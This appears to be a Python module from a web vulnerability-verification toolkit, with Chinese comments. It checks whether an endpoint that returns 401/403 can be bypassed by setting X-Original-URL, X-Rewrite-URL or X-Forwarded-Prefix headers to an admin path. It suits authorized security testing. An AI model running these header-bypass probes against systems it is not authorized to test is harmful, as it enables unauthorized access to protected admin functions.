"""Oracle：访问控制绕过（路径头 / 方法 / 状态位）。

ctx:
  url          公开端点（预期 401/403）
  admin_path   受保护路径，如 /admin
  markers      成立标志（列表，全部出现才算命中）
  method       默认 GET
  proxy        可选，如 http://127.0.0.1:7890
"""
from __future__ import annotations

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from _common import http, parse_args, write_out  # noqa: E402

VARIANTS = [
    ("baseline", {}),
    ("X-Original-URL", {"X-Original-URL": "{admin}"}),
    ("X-Rewrite-URL", {"X-Rewrite-URL": "{admin}"}),
    ("X-Forwarded-Prefix", {"X-Forwarded-Prefix": "{admin}"}),
]


def verify(ctx: dict) -> dict:
    url = ctx["url"]
    admin = ctx.get("admin_path", "/admin")
    markers = ctx.get("markers") or ["admin"]
    method = ctx.get("method", "GET")
    proxy = ctx.get("proxy")
    base_headers = dict(ctx.get("headers") or {})

    baseline = None
    for name, extra in VARIANTS:
        headers = dict(base_headers)
        headers.update({k: v.format(admin=admin) for k, v in extra.items()})
        r = http(url, method, headers, "", proxy=proxy)
        hit = r["status"] == 200 and all(m in r["text"] for m in markers)
        if name == "baseline":
            baseline = r
        if hit and name != "baseline":
            return {"ok": True,
                    "detail": f"变体 {name} 命中：{r['status']} 且含 {markers}（基线 {baseline['status']}）",
                    "request": r["raw_request"], "response": r["raw_response"]}
    status = baseline["status"] if baseline else "?"
    return {"ok": False, "detail": f"全部变体未命中（基线 {status}）",
            "request": baseline["raw_request"] if baseline else "",
            "response": baseline["raw_response"] if baseline else ""}


if __name__ == "__main__":
    data, out = parse_args()
    write_out(out, **verify(data.get("ctx", {})))
